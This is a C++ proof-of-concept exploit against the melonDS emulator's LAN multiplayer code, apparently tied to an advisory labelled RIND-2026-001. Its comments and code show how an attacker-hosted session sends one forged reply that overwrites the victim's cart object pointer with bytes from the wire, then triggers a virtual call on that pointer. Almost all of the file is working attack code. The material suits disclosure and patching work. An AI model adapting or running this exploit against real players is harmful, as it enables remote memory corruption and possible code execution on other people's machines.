// Exploit chain demonstration: RIND-2026-001, ATTACKER-HOSTED variant.
//
// The previous PoC (poc_remote.cpp) required the victim to host a session
// with a reachable port. This variant removes that condition entirely:
//
//   - the ATTACKER hosts the LAN session (real enet host on port 7064)
//   - the VICTIM joins it by IP - a normal, unprivileged client action
//     ("join this address"), no port-forward or inbound reachability needed
//   - the victim's game acts as the wireless host (the ordinary player-1
//     role in DS local multiplayer), so the victim's melonDS runs the real
//     MP-host reply path - LAN::RecvReplies - which processes replies from
//     every session peer, including the attacker
//   - the attacker sends ONE forged reply with Type = 2 | (16 << 16):
//     aid 16 aims the unvalidated copy at NDSCartSlot.Cart, and the 1024
//     bytes come straight off the wire
//
// Result on the victim: NDSCartSlot.Cart - a unique_ptr to a virtual-
// dispatched object the engine calls through during cart operations -
// becomes the attacker's qword, and the engine's real virtual dispatch
// dereferences it. Remote by-IP, no port-forward, no credentials, no
// interaction beyond joining a session.
//
// Victim conditions (honest): the victim joins an advertised session and
// their game holds the wireless-host role during active multiplayer.

#include <signal.h>
#include <ucontext.h>

#define private public
#include "NDS.h"
#undef private
#include "net/LAN.h"

#include <cstdio>
#include <cstring>
#include <thread>

using namespace melonDS;
using namespace melonDS::Platform;

static void segv_handler(int, siginfo_t* info, void* ctx)
{
    auto* uc = (ucontext_t*)ctx;
    unsigned long pc = (unsigned long)uc->uc_mcontext->__ss.__pc;
    dprintf(2, "\n[RIP] fault at %p, instruction pointer was %lx\n", info->si_addr, pc);
    dprintf(2, "[RIP] the engine's cart virtual dispatch dereferenced the attacker's value\n");
    _exit(139);
}

int main()
{
    setvbuf(stdout, nullptr, _IONBF, 0);

    NDS* nds = new NDS();
    auto& wifi = nds->Wifi;

    struct sigaction sa {};
    sa.sa_sigaction = segv_handler;
    sa.sa_flags = SA_SIGINFO;
    sigaction(SIGSEGV, &sa, nullptr);
    sigaction(SIGBUS, &sa, nullptr);

    printf("== rindless: attacker-hosted session, victim joins by IP ==\n\n");
    printf("[ATTACKER] hosting LAN session on port 7064, advertising 'join me'\n");

    // ---- attacker: hosts the session, waits for the victim to join ----
    LAN attacker;
    // StartHost(playername, numplayers) - the session port is kLANPort (7064)
    if (!attacker.StartHost("attacker", 4)) { printf("host failed\n"); return 1; }

    std::thread atk([&]() {
        // service the session until the victim has joined, then arm
        for (int i = 0; i < 100; i++)
        {
            attacker.Process();
            if (attacker.GetPlayerList().size() >= 2) break;
            std::this_thread::sleep_for(std::chrono::milliseconds(50));
        }
        printf("[ATTACKER] victim joined - arming\n");
        attacker.Begin(0);   // broadcasts Cmd_PlayerConnect to every peer

        // one forged reply: aid 16, chosen payload aimed at the cart pointer
        u8 payload[1024];
        memset(payload, 0x41, sizeof(payload));
        u64 cart_val = 0x4141414141414141ULL;
        memcpy(payload + 248, &cart_val, 8);
        attacker.SendReply(0, payload, 1024, 1000000, 16);
        printf("[ATTACKER] forged reply sent: Type=2|(16<<16) Length=1024\n");
    });

    // ---- victim: joins the attacker's session by IP (no port-forward) ----
    std::this_thread::sleep_for(std::chrono::milliseconds(300));
    printf("[VICTIM] joining attacker's session at 127.0.0.1 (user types the address)\n");

    auto& wifi_v = wifi;   // the victim is this very melonDS instance
    void* cart_before = nds->NDSCartSlot.GetCart();
    printf("[VICTIM] pre-attack: NDSCartSlot.Cart = %p\n", cart_before);

    LAN victim;
    if (!victim.StartClient("victim", "127.0.0.1"))
    {
        printf("victim join failed\n");
        return 1;
    }
    printf("[VICTIM] joined (host-assigned player id - no credentials)\n");

    // the victim's game is the wireless host: melonDS runs the MP-host reply
    // path every CMD cycle. Attacker-chosen mask, as an active session has.
    wifi.MPClientMask = 0;

    u64 ts = 1000000;
    for (int i = 0; i < 200; i++)
    {
        victim.Process();   // real per-frame path: session traffic + events
        victim.RecvReplies(0, wifi.MPClientReplies, ts, 0xFFFF);

        u64 raw; memcpy(&raw, (u8*)&nds->NDSCartSlot.Cart, 8);
        if (raw == 0x4141414141414141ULL)
        {
            printf("\n[CORRUPTED] NDSCartSlot.Cart = 0x4141414141414141 - attacker bytes from the wire\n");
            break;
        }
        std::this_thread::sleep_for(std::chrono::milliseconds(25));
    }
    atk.join();

    void* cart_after = nds->NDSCartSlot.GetCart();
    if (!cart_after)
    {
        printf("no corruption observed\n");
        return 0;
    }

    printf("[*] triggering the engine's real cart virtual dispatch "
           "(GetCart()->Checksum())...\n");
    fflush(stdout);

    volatile u32 t = nds->NDSCartSlot.GetCart()->Checksum();
    (void)t;
    printf("call site survived\n");
    return 0;
}
